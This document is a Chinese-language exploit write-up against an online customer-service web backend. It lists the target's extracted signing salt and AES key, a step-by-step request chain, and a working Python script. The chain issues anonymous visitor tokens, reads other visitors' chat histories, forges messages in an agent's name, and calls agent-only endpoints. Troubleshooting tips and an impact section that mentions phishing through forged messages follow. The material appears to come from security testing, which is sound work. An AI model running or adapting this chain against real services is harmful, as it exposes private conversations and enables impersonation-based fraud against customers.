# INS 在线客服后端：匿名访客 token 越权读写任意会话 + 坐席接口未授权

## 0. 适用面与前提

- 目标形态：在线客服 SPA，入口形如 `https://<HOST>/client_chatpc?token=<platform_token>`，前端通过 `/assets-security-*/useRequest-*.js` 统一发 `timestamp` + `sign`，响应体为 AES 加密信封。
- 前置条件：
  1. `platform_token` 公开可获取（前端 config / 入口 URL），本目标为 `ins`；
  2. 能从目标前端 bundle 离线还原三个常量：`SIGN_SALT`、`AES_KEY`、`IV_PREFIX`；
  3. 无需任何账号、验证码、注册。
- 本目标实测常量（换目标需重新从 bundle 还原，不要硬套）：
  - `SIGN_SALT = "aF1A4aF7000C045M636A9123B12E5tg1"`
  - `AES_KEY   = b"8a2d65gha683bd0e40e5b156ef25e902"`（32 字节 → AES-256-CBC）
  - `IV_PREFIX = "8c62m6172g"`（10 字符，拼接响应里的 6 字符 suffix 成 16 字节 IV）

## 1. 签名算法（所有请求通用）

```
sign = lower( md5( timestamp + "api/" + path_without_leading_slash + METHOD_UPPER + SIGN_SALT ) )
```

- 请求头放 `timestamp` 与 `sign`；`path` 不含 query string，例：`api/touristLogins`、`api/messageLoads`。
- `timestamp` 单位（秒/毫秒）与前端保持一致，与服务端时间偏差过大将被拒。

## 2. 响应信封解密

响应形如：

```json
{"code":200,"msg":"success","data":{"suffix":"<6字符>","data":"<base64 密文>"}}
```

```python
AES-256-CBC(key=AES_KEY, iv=(IV_PREFIX + suffix).encode()).decrypt(base64.b64decode(data))
# 去 PKCS7 padding 后为明文 JSON
```

## 3. 完整复现链（按序，每步都可单独判定）

| # | 请求 | 证明什么 |
|---|------|----------|
| 1 | `POST /api/touristLogins` body `{"platform_token":"ins"}` | 公开 token 免验证码自助签发访客身份，解密得 `token=<visitor_id>_<rand>` |
| 2 | `GET /api/touristDetails`（带 token 头） | token 对应真实访客身份，返回自身 id / 绑定坐席 id |
| 3 | `GET /api/messageLoads?from_id=<他人id>&to_id=<坐席id>` | **越权读**：不校验 token 与 from_id/to_id 归属，直接返回他人会话全文 |
| 4 | `POST /api/chatSaves` body `{"id":0,"platform_id":<pid>,"from_id":<坐席id>,"to_id":<目标id>,"content":"...","type":"text","is_read":0,"created_at":"...","updated_at":"..."}` | **越权写**：以任意 from_id 伪造坐席/他人发言，写入任意会话 |
| 5 | 再 `GET /api/messageLoads?from_id=<坐席id>&to_id=<目标id>` | 回读刚才伪造的消息，闭环确认 |
| 6 | `POST /api/transfers` body `{"visitor_id":<id>,"server_id":<坐席id>}`；`POST /api/quickReplies` body `{"content":"..."}` | 坐席侧接口对访客 token 开放（无角色校验） |
| 7 | `POST /api/quickReplyRemoves` | 清理第 6 步产生的快速回复数据（避免留垃圾） |

## 4. 参考脚本

```python
import hashlib, time, base64, json, sys, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

HOST   = sys.argv[1].rstrip("/")            # https://<HOST>
SALT   = "aF1A4aF7000C045M636A9123B12E5tg1" # 从 useRequest-*.js 还原
KEY    = b"8a2d65gha683bd0e40e5b156ef25e902"# AES-256 key（32B）
IVP    = "8c62m6172g"                       # iv 前缀（10B）

s = requests.Session(); s.trust_env = False

def hdr(path, method="POST"):
    ts = str(int(time.time()))
    sign = hashlib.md5((ts + "api/" + path.lstrip("/") + method.upper() + SALT).encode()).hexdigest().lower()
    return {"timestamp": ts, "sign": sign}

def dec(suffix, b64):
    c = AES.new(KEY, AES.MODE_CBC, (IVP + suffix).encode())
    return json.loads(unpad(c.decrypt(base64.b64decode(b64)), 16))

def call(method, path, token=None, payload=None, params=None):
    h = hdr(path, method)
    if token: h["token"] = token
    url = HOST + "/api/" + path.lstrip("/")
    r = s.request(method, url, headers=h, json=payload, params=params, timeout=20)
    j = r.json()
    if isinstance(j.get("data"), dict) and "suffix" in j["data"]:
        j["plain"] = dec(j["data"]["suffix"], j["data"]["data"])
    return j

# 1) 匿名换访客 token
r = call("POST", "touristLogins", payload={"platform_token": "ins"})
print(r["plain"])                      # -> {"token": "<vid>_<rand>", ...}
token = r["plain"]["token"]

# 2) 自身身份（拿到 server 坐席 id）
print(call("GET", "touristDetails", token=token)["plain"])

# 3~5) 读他人会话 / 伪造写入 / 回读（用自己两条消息做无副作用证明亦可）
# print(call("GET", "messageLoads", token=token, params={"from_id": VICTIM, "to_id": AGENT})["plain"])
```

## 5. 判据与常见失败

- 成立判据：第 1 步 `code=200` 且解出 `token`；第 3 步返回**非本 token 归属**的会话消息；第 4 步 `code=200` 且第 5 步能读回。
- `sign` 错：检查 path 是否带/不带 `api/` 前缀、METHOD 大小写、timestamp 秒 vs 毫秒、md5 是否转小写。
- 解密乱码：iv 拼接顺序（前缀在前 + suffix 在后）、key 长度必须 32 字节（走 AES-256），密文 base64 是否被二次转义。
- `422 / 文件格式错误`：目标可能已加 WAF 或签名常量已轮换，重新拉取最新 bundle。

## 6. 阴性对照（不要在这条链上往下钻）

`/api/uploadFiles` 对 txt/php/html/svg 一律 422「不支持的文件类型」，伪装 png 返回 422「文件格式错误」，合法 png 会被 GD 重编码为 JPEG 并随机改名 —— 后缀白名单 + 重编码把可执行面封死。本链路结论仅到「会话数据越权读写 + 坐席接口未授权」，**未获得命令执行或数据库读写**。

## 7. 影响

- 任意匿名方读取全站访客与坐席的历史聊天（含联系方式、URL、业务指令等 PII）；
- 可注入伪造的"坐席发言"实施钓鱼/诈骗（社工面比单纯读数据更危险）；
- 可越权转移会话、创建/删除坐席快速回复，干扰正常运营。
